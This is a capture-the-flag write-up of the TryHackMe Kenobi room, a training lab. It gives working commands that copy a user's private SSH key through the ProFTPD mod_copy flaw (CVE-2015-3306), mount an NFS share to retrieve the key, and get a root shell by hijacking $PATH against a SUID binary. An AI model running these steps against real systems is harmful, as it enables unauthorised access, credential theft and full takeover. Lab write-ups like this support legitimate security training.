# TryHackMe - Kenobi Writeup

![Platform](https://shields.io)
![OS](https://shields.io)
![Difficulty](https://shields.io)
![Status](https://shields.io)

- **Room:** [Kenobi](https://tryhackme.com/room/kenobi)
- **Date:** 2026-11-30
- **Techniques:** SMB Enumeration, NFSv3 Mounting, ProFTPD 1.3.5 (`CVE-2015-3306` / `mod_copy`), SSH Key Auth, SUID + `$PATH` Hijacking.

---

## 1. Kill Chain Summary

1. **Enumeration (SMB & RPC/NFS):** Discovered `log.txt` inside an anonymous SMB share revealing the ProFTPD configuration and the path to `kenobi`'s private SSH key. Identified an exposed `/var` NFS export via `showmount`.
2. **Exploitation (ProFTPD `mod_copy`):** Abused `CVE-2015-3306` to copy `/home/kenobi/.ssh/id_rsa` into `/var/tmp` without authentication.
3. **Initial Access:** Mounted the NFS share locally, retrieved the private key, adjusted permissions (`chmod 600`), and logged in as `kenobi` via SSH.
4. **Privilege Escalation (SUID + `$PATH`):** Found a custom SUID binary (`/usr/bin/menu`) invoking `curl` using a relative path. Hijacked `$PATH` with a malicious `curl` binary in `/tmp` to spawn a root shell.

---

## 2. Enumeration

### Port Scanning
```bash
sudo nmap -sS -sV -sC -T4 <TARGET_IP>
```
<img width="827" height="427" alt="image" src="https://github.com/user-attachments/assets/3ddd7d49-3b68-4fb5-8f02-7553b71db945" />

### SMB & NFS Enumeration
```bash
# List available SMB shares
smbclient -L //<TARGET_IP> -N

<img width="776" height="198" alt="image" src="https://github.com/user-attachments/assets/6a6cbbdc-0a42-4dfe-9bb3-de9412d19ef5" />

# Connect to the anonymous share and download log.txt
smbclient //<TARGET_IP>/anonymous -N
# smb: \> get log.txt

<img width="935" height="303" alt="image" src="https://github.com/user-attachments/assets/51b5d0d9-f3fb-4b74-b1a8-5cc95ce0c4a2" />

# Check exposed NFS exports
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount <TARGET_IP>
# Export list: /var *
```
<img width="719" height="252" alt="image" src="https://github.com/user-attachments/assets/7b78a4b3-8c3b-4c23-8d31-2fa35c514e09" />

## 3. Initial Access

### Exploiting ProFTPD 1.3.5 (`CVE-2015-3306`)
The `mod_copy` module in ProFTPD 1.3.5 allows unauthenticated users to copy files across the filesystem using `SITE CPFR` (Copy From) and `SITE CPTO` (Copy To).

```bash
nc <TARGET_IP> 21
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```
<img width="714" height="313" alt="image" src="https://github.com/user-attachments/assets/0927d90c-9520-4fd4-af29-2b19f018d7c2" />

### Mounting NFS & SSH Login
```bash
mkdir -p ~/THM/kenobi_var
sudo mount -t nfs -o vers=3,nolock <TARGET_IP>:/var ~/THM/kenobi_var

cp ~/THM/kenobi_var/tmp/id_rsa .
chmod 600 id_rsa
ssh -i id_rsa kenobi@<TARGET_IP>
```

---

## 4. Privilege Escalation

### SUID Binary Discovery
```bash
find / -perm -u=s -type f 2>/dev/null
```
Among standard system binaries, a custom executable stood out: **`/usr/bin/menu`**.

### Binary Analysis & `$PATH` Hijacking
Running `strings /usr/bin/menu` revealed that option `1` (`status check`) executes `curl -I localhost` without specifying the full path (`/usr/bin/curl`).

```bash
cd /tmp
echo "/bin/sh" > curl
chmod 777 curl
export PATH=/tmp:\$PATH
/usr/bin/menu
# Select option 1 -> spawns a root shell (euid=0)
```

---

